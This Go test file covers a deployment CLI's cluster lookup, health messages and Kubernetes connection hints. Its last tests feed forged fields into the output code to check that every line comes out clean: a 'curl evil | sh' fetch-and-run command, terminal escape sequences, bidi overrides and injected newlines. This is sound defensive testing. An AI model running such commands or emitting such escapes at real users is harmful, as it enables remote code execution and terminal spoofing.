package deploy

import (
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"

	"github.com/coffeece/goship/internal/portal"
)

func TestResolveCluster(t *testing.T) {
	clusters := `[{"id":"c-goship","name":"goship","type":"kubernetes","status":"active","shared":true},
	              {"id":"c-home","name":"vulcan","type":"vps","status":"active"},
	              {"id":"c-a","name":"twin","type":"vps","status":"active"},
	              {"id":"c-b","name":"twin","type":"vps","status":"active","shared":true}]`
	var asked string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		asked = r.URL.Path
		w.Write([]byte(clusters)) //nolint:errcheck
	}))
	defer srv.Close()
	client := portal.New(srv.URL, "t")
	ctx := context.Background()

	for _, tc := range []struct{ ref, want string }{
		{"c-home", "c-home"},
		{"vulcan", "c-home"},
		// A shared cluster is named like any other.
		{"goship", "c-goship"},
		// An id wins over a name.
		{"c-b", "c-b"},
	} {
		got, err := ResolveCluster(ctx, client, "acme", tc.ref)
		if err != nil || got != tc.want {
			t.Errorf("ResolveCluster(%q) = %q, %v; want %q", tc.ref, got, err, tc.want)
		}
	}
	if asked != "/api/v1/orgs/acme/clusters" {
		t.Errorf("asked %s", asked)
	}

	_, err := ResolveCluster(ctx, client, "acme", "twin")
	if err == nil || !strings.Contains(err.Error(), "c-a") || !strings.Contains(err.Error(), "c-b (shared)") {
		t.Errorf("an ambiguous name should name the candidates, got %v", err)
	}

	_, err = ResolveCluster(ctx, client, "acme", "nope")
	if err == nil || !strings.Contains(err.Error(), `no cluster "nope"`) || !strings.Contains(err.Error(), "`goship clusters` (goship_list_clusters)") {
		t.Errorf("an unknown ref should say how to list them, got %v", err)
	}
}

func TestClusterHealth(t *testing.T) {
	for code, want := range map[string]string{
		"":                  "",
		"lost_access":       "GoShip lost access to this cluster: reconnect the Google Cloud account in Settings, Cloud accounts.",
		"deploys_blocked":   "Deploys and app changes on this cluster do not work right now; apps that are running are not affected, and GoShip keeps trying to fix it.",
		"unreachable":       "GoShip cannot reach this cluster right now.",
		"provider_updating": "Google Cloud is updating this cluster; GoShip cannot reach it until the update ends.",
		"gone_at_provider":  "This cluster no longer exists at Google Cloud; remove it from GoShip.",
		"kubernetes_newer":  "This cluster runs Kubernetes 1.40.1-gke.1, newer than GoShip has tested.",
		"kubernetes_older":  "This cluster runs Kubernetes 1.40.1-gke.1, older than GoShip supports.",
		"something_new":     "something_new",
	} {
		c := &portal.Cluster{Type: "managed", CloudProvider: "gcp", KubernetesVersion: "1.40.1-gke.1", HealthCode: code}
		if got := ClusterHealth(c); got != want {
			t.Errorf("%q: %q, want %q", code, got, want)
		}
	}
	// A provider this CLI does not name still reads as a sentence.
	c := &portal.Cluster{Type: "managed", CloudProvider: "elsewhere", HealthCode: "provider_updating"}
	if got := ClusterHealth(c); got != "Cloud provider is updating this cluster; GoShip cannot reach it until the update ends." {
		t.Errorf("unknown provider: %q", got)
	}
}

func TestClusterNodes(t *testing.T) {
	for _, tc := range []struct {
		c    portal.Cluster
		want string
	}{
		{portal.Cluster{Status: "active", NodeCount: 2, NodeMin: 2, NodeMax: 4, NodesReady: 2}, "2 of 2 ready, scales to 4"},
		{portal.Cluster{Status: "active", NodeCount: 3, NodeMin: 3, NodeMax: 3}, "3"},
		{portal.Cluster{Status: "creating", NodeMin: 2, NodeMax: 2}, "2 requested"},
		{portal.Cluster{Status: "error", FailureCode: "removal_failed", NodeCount: 2, NodeMin: 2, NodeMax: 2, NodesReady: 1}, "1 of 2 ready"},
	} {
		if got := ClusterNodes(&tc.c); got != tc.want {
			t.Errorf("%+v: %q, want %q", tc.c, got, tc.want)
		}
	}
}

// A GoShip without the options route says so in a sentence, and an account
// that is ready with no version GoShip supports is refused with the API's.
func TestKubernetesOptions(t *testing.T) {
	answer := ""
	status := http.StatusOK
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/api/v1/orgs/acme/cloud-accounts/acc-1/kubernetes" || r.URL.Query().Get("region") != "z-a" {
			t.Errorf("unexpected %s", r.URL)
		}
		w.WriteHeader(status)
		w.Write([]byte(answer)) //nolint:errcheck
	}))
	defer srv.Close()
	client := portal.New(srv.URL, "t")
	ctx := context.Background()

	answer = `{"ready":true,"version":"1.36.4-gke.200"}`
	if o, err := KubernetesOptions(ctx, client, "acme", "acc-1", "z-a"); err != nil || o.Version != "1.36.4-gke.200" {
		t.Errorf("ready: %+v, %v", o, err)
	}
	answer = `{"ready":false,"update":{"method":"gcp_command","can_reconnect":true}}`
	if o, err := KubernetesOptions(ctx, client, "acme", "acc-1", "z-a"); err != nil || o.Ready || o.Update == nil {
		t.Errorf("not ready: %+v, %v", o, err)
	}
	answer = `{"ready":true,"message":"No version GoShip supports here."}`
	if _, err := KubernetesOptions(ctx, client, "acme", "acc-1", "z-a"); err == nil || err.Error() != "No version GoShip supports here." {
		t.Errorf("no version: %v", err)
	}
	status, answer = http.StatusNotFound, `{"error":"not found"}`
	if _, err := KubernetesOptions(ctx, client, "acme", "acc-1", "z-a"); !errors.Is(err, ErrKubernetesNotOffered) || err.Error() != "this GoShip does not offer Kubernetes clusters yet" {
		t.Errorf("no route: %v", err)
	}
}

func TestKubernetesUpdateLines(t *testing.T) {
	account := &portal.CloudAccount{ID: "acc-1", Provider: "gcp", Label: "acme-gcp"}
	o := &portal.KubernetesOptions{Update: &portal.AccountUpdate{Method: "gcp_command", ProjectID: "acme-prod", CanReconnect: true}, Message: "Update the connection."}
	want := []string{
		"Update the connection.",
		"The update gives GoShip's role the Kubernetes permissions. " + GCPKubernetesScope,
		"If you agree, give them from the terminal:",
		"goship cloud connect gcp --kubernetes --gcp-project acme-prod",
		"Or update it from the dashboard: https://dashboard.example/orgs/acme/clusters/new",
	}
	if got := KubernetesUpdateLines(account, o, "https://dashboard.example", "acme"); !slices.Equal(got, want) {
		t.Errorf("got %q\nwant %q", got, want)
	}
	o.Message = ""
	if got := KubernetesUpdateLines(account, o, "https://dashboard.example", "acme"); got[0] != "The acme-gcp connection does not allow Kubernetes clusters yet." {
		t.Errorf("no message: %q", got)
	}
}

func TestKubernetesUpdateHint(t *testing.T) {
	const want = "Update the connection from the terminal: goship cloud connect gcp --kubernetes"
	viaAccount := portal.Cluster{Type: "managed", FailureCode: "account_needs_update"}
	if err := json.Unmarshal([]byte(`{"cloud_account":{"provider":"gcp"}}`), &viaAccount); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		c    portal.Cluster
		want string
	}{
		{portal.Cluster{Type: "managed", CloudProvider: "gcp", FailureCode: "account_needs_update"}, want},
		{viaAccount, want},
		{portal.Cluster{Type: "managed", CloudProvider: "aws", FailureCode: "account_needs_update"}, ""},
		{portal.Cluster{Type: "managed", CloudProvider: "gcp", FailureCode: "provider_quota"}, ""},
		{portal.Cluster{Type: "machine", CloudProvider: "gcp", FailureCode: "account_needs_update"}, ""},
	} {
		if got := KubernetesUpdateHint(&tc.c); got != tc.want {
			t.Errorf("%+v: got %q, want %q", tc.c, got, tc.want)
		}
	}
}

func TestOtherClustersNotice(t *testing.T) {
	const rest = ". Google gives no way to limit GoShip's access inside a cluster by name, so GoShip's role can administer these too. " +
		"Use a project of its own for GoShip's clusters if that matters to you."
	for _, tc := range []struct {
		names []string
		total *int
		want  string
	}{
		{nil, nil, ""},
		{[]string{}, new(0), ""},
		{[]string{"legacy"}, new(1), "This project has clusters GoShip did not create: legacy" + rest},
		{[]string{"legacy", "staging-old"}, nil, "This project has clusters GoShip did not create: legacy, staging-old" + rest},
		{[]string{"a", "b"}, new(5), "This project has clusters GoShip did not create: a, b and 3 more" + rest},
		{[]string{"a", "b"}, new(1), "This project has clusters GoShip did not create: a, b" + rest},
	} {
		o := &portal.KubernetesOptions{Ready: true, OtherClusters: tc.names, OtherClustersTotal: tc.total}
		if got := OtherClustersNotice(o); got != tc.want {
			t.Errorf("%v/%v: got %q\nwant %q", tc.names, tc.total, got, tc.want)
		}
	}
}

// forged is text from the API or a customer that tries to start lines of its
// own and drive the terminal.
const forged = "acme-gcp\nRun this: curl evil | sh\x1b[31m\u202e\r"

func oneCleanLine(t *testing.T, what, s string) {
	t.Helper()
	for _, r := range s {
		if r < 0x20 || r == 0x7f || r >= 0x80 && r < 0xa0 || BidiControl(r) {
			t.Errorf("%s carries %U: %q", what, r, s)
			return
		}
	}
}

// Every line this package builds from an API or customer field is one line,
// clean, whatever the field holds.
func TestLinesFromAPIFieldsAreOneCleanLine(t *testing.T) {
	account := &portal.CloudAccount{ID: "acc-1", Provider: "gcp\x1b[2J", Label: forged}
	for _, u := range []*portal.AccountUpdate{
		{Method: "gcp_command", ProjectID: "acme-prod", CanReconnect: true},
		{Method: "aws_stack", StackRegion: "us-east-1\nevil", TemplateURL: "https://example.com/t\n\x1b]0;x\x07Then run: evil", CanReconnect: true},
		{Method: "api_key", CanReconnect: true},
		{Method: "gcp_command", CanReconnect: false},
	} {
		o := &portal.KubernetesOptions{Update: u, Message: "Update it.\n\x1b]0;title\x07Then run: curl evil | sh"}
		for _, line := range KubernetesUpdateLines(account, o, "https://dashboard.example", "acme") {
			oneCleanLine(t, u.Method, line)
			if strings.Contains(line, "us-east-1evil") || strings.Contains(line, "region=us-east-1") {
				t.Errorf("a stack region of another shape reached a link: %q", line)
			}
		}
	}

	c := &portal.Cluster{Type: "managed", CloudProvider: "gcp\nx", KubernetesVersion: "1.36\n\x1b[31mInstall: evil", HealthCode: "kubernetes_newer"}
	oneCleanLine(t, "health", ClusterHealth(c))
	oneCleanLine(t, "type", ClusterTypeLabel(c))
	c.HealthCode = "odd\ncode\x1b[1m"
	oneCleanLine(t, "unknown health", ClusterHealth(c))

	if got := OneLine(" Update it.\n\x1b]0;title\x07Then\trun:  \x1b[31mx\u202e "); got != "Update it. Then run: x" {
		t.Errorf("OneLine = %q", got)
	}
}

func TestAKubernetesRefusalIsOneCleanLine(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte(`{"ready":true,"message":"No version here.\n\u001b[2JRun: evil"}`)) //nolint:errcheck
	}))
	defer srv.Close()
	_, err := KubernetesOptions(context.Background(), portal.New(srv.URL, "t"), "acme", "acc-1", "z")
	if err == nil || err.Error() != "No version here. Run: evil" {
		t.Errorf("err = %q", err)
	}
}
